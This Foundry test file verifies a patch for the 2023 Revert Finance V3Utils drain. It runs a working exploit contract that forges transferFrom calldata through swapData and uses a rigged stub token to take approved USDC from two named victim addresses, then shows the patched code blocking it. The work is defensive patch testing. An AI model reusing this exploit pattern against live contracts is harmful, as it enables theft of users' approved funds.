// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Revert Finance V3Utils drain (Feb 2023).
//
// The fix (patch/fix.diff): V3Utils._swap() no longer reads the call target from the
// caller's swapData. It decodes swapData as (allowanceTarget, data) and always calls the
// fixed swapRouter, the 0x Exchange Proxy, which is what Revert's redeployed V3Utils does
// (there as a constructor-set immutable; here as a constant, because the patch is etched
// over the deployed runtime). patch/runtime/<address>.hex is the patched source compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-02-RevertFinance_exp --match-path test/RevertFinance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface IV3Utils {
    struct SwapParams {
        address tokenIn;
        address tokenOut;
        uint256 amountIn;
        uint256 minAmountOut;
        address recipient; // recipient of tokenOut and leftover tokenIn (if any leftover)
        bytes swapData;
        bool unwrap; // if tokenIn or tokenOut is WETH - unwrap
    }

    function swap(SwapParams calldata params) external payable returns (uint256 amountOut);
}

IV3Utils constant UTILS = IV3Utils(0x531110418d8591C92e9cBBFC722Db8FFb604FAFD);
IERC20Like constant USDC = IERC20Like(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
address constant ZEROX_EXCHANGE_PROXY = 0xDef1C0ded9bec7F1a1670819833240f027b25EfF;
address constant VICTIM_1 = 0x067D0F9089743271058D4Bf2a1a29f4E9C6fdd1b;
address constant VICTIM_2 = 0x4107A0A4a50AC2c4cc8C5a3954Bc01ff134506b2;

/// The DeFiHackLabs attack from test/RevertFinance_exp.sol (ContractTest.testExploit),
/// moved into its own contract so it can run against both versions. The contract is
/// both the caller of V3Utils.swap() and the fake tokenIn/tokenOut stub.
/// `reencode` = false is the original attack; true re-encodes swapData in the patched
/// (allowanceTarget, data) layout, i.e. an attacker who adapts to the fix.
contract RevertFinanceAttacker {
    address[2] internal victims = [VICTIM_1, VICTIM_2];
    uint256 internal counter;

    function run(bool reencode) external {
        for (uint256 i; i < victims.length; ++i) {
            uint256 transferAmount = USDC.balanceOf(victims[i]);
            if (USDC.allowance(victims[i], address(UTILS)) < transferAmount) {
                transferAmount = USDC.allowance(victims[i], address(UTILS));
                if (transferAmount == 0) continue;
            }
            bytes memory data = abi.encodeWithSignature(
                "transferFrom(address,address,uint256)", victims[i], address(this), transferAmount
            );
            bytes memory swapdata =
                reencode ? abi.encode(address(this), data) : abi.encode(address(USDC), address(this), data);
            IV3Utils.SwapParams memory params = IV3Utils.SwapParams({
                tokenIn: address(this),
                tokenOut: address(this),
                amountIn: 1,
                minAmountOut: 0,
                recipient: address(this),
                swapData: swapdata,
                unwrap: false
            });
            UTILS.swap(params);
            counter--;
        }
    }

    // --- stub ERC20 the attacker points V3Utils's tokenIn/tokenOut at ---
    function transferFrom(address, address, uint256) external returns (bool) {
        counter++;
        return true;
    }

    function approve(address, uint256) external returns (bool) {
        return true;
    }

    function transfer(address, uint256) external returns (bool) {
        return true;
    }

    function balanceOf(address) external view returns (uint256) {
        if (counter == 1) return 1;
        else return 0;
    }
}

/// Minimal ERC20 for the honest-swap test.
contract TestToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// Stand-in for the 0x Exchange Proxy (not in this fork snapshot), etched at its address
/// for the honest-swap test: pulls tokenIn from the caller via allowance, pays tokenOut.
contract MockZeroExRouter {
    function sellToken(address tokenIn, address tokenOut, uint256 amountIn, uint256 amountOut) external {
        TestToken(tokenIn).transferFrom(msg.sender, address(this), amountIn);
        TestToken(tokenOut).transfer(msg.sender, amountOut);
    }
}

contract RevertFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x531110418d8591c92e9cbbfc722db8ffb604fafd.hex";
    // victim 1 is drained to its balance, victim 2 to its allowance (output.txt)
    uint256 constant STOLEN = 19_805_581_627; // 19,805.581627 USDC

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_653_389);
        vm.label(address(UTILS), "V3Utils");
        vm.label(address(USDC), "USDC");
        vm.label(VICTIM_1, "victim1");
        vm.label(VICTIM_2, "victim2");
    }

    function _applyPatch() internal {
        vm.etch(address(UTILS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _victimsUsdc() internal view returns (uint256) {
        return USDC.balanceOf(VICTIM_1) + USDC.balanceOf(VICTIM_2);
    }

    /// Control: the unpatched V3Utils lets the attacker move the victims' USDC.
    function test_vulnerable_drainsApprovers() public {
        uint256 victimsBefore = _victimsUsdc();
        RevertFinanceAttacker attacker = new RevertFinanceAttacker();
        attacker.run(false);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: victims lost", victimsBefore - _victimsUsdc(), 6);
        assertEq(USDC.balanceOf(address(attacker)), STOLEN, "attacker takes 19,805.581627 USDC");
        assertEq(victimsBefore - _victimsUsdc(), STOLEN, "victims lose it");
    }

    /// The patched V3Utils: the same attack reverts in _swap() and no USDC moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 v1 = USDC.balanceOf(VICTIM_1);
        uint256 v2 = USDC.balanceOf(VICTIM_2);
        RevertFinanceAttacker attacker = new RevertFinanceAttacker();
        vm.expectRevert(bytes(""));
        attacker.run(false);
        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: victims USDC", _victimsUsdc(), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(USDC.balanceOf(VICTIM_1), v1, "victim 1 keeps its USDC");
        assertEq(USDC.balanceOf(VICTIM_2), v2, "victim 2 keeps its USDC");
    }

    /// An attacker who re-encodes swapData in the new (allowanceTarget, data) layout still
    /// cannot reach USDC: the data goes to the fixed router, never to the token.
    function test_patched_reencodedAttackCannotReachUsdc() public {
        _applyPatch();
        uint256 victimsBefore = _victimsUsdc();
        RevertFinanceAttacker attacker = new RevertFinanceAttacker();
        try attacker.run(true) {} catch {}
        emit log_named_decimal_uint("patched (re-encoded): attacker USDC", USDC.balanceOf(address(attacker)), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(_victimsUsdc(), victimsBefore, "victims keep their USDC");
    }

    /// The patch keeps swap() working for honest users routed through the 0x Exchange Proxy.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        vm.etch(ZEROX_EXCHANGE_PROXY, type(MockZeroExRouter).runtimeCode);
        TestToken tokenA = new TestToken();
        TestToken tokenB = new TestToken();
        tokenB.mint(ZEROX_EXCHANGE_PROXY, 1_000e18);

        address alice = makeAddr("alice");
        tokenA.mint(alice, 100e18);
        vm.prank(alice);
        tokenA.approve(address(UTILS), 100e18);

        bytes memory data = abi.encodeCall(
            MockZeroExRouter.sellToken, (address(tokenA), address(tokenB), 100e18, 99e18)
        );
        IV3Utils.SwapParams memory params = IV3Utils.SwapParams({
            tokenIn: address(tokenA),
            tokenOut: address(tokenB),
            amountIn: 100e18,
            minAmountOut: 98e18,
            recipient: alice,
            swapData: abi.encode(ZEROX_EXCHANGE_PROXY, data),
            unwrap: false
        });
        vm.prank(alice);
        uint256 amountOut = UTILS.swap(params);

        assertEq(amountOut, 99e18, "swap() returns the router's output");
        assertEq(tokenA.balanceOf(alice), 0, "alice sold 100 A");
        assertEq(tokenB.balanceOf(alice), 99e18, "alice received 99 B");
        assertEq(tokenA.balanceOf(ZEROX_EXCHANGE_PROXY), 100e18, "router received the 100 A");
        assertEq(tokenA.balanceOf(address(UTILS)), 0, "V3Utils keeps no tokenIn");
        assertEq(tokenB.balanceOf(address(UTILS)), 0, "V3Utils keeps no tokenOut");
        assertEq(tokenA.allowance(address(UTILS), ZEROX_EXCHANGE_PROXY), 0, "router allowance reset");

        // the slippage check still applies
        tokenA.mint(alice, 100e18);
        vm.prank(alice);
        tokenA.approve(address(UTILS), 100e18);
        params.minAmountOut = 99e18 + 1;
        vm.prank(alice);
        vm.expectRevert(bytes4(keccak256("SlippageError()")));
        UTILS.swap(params);
    }
}
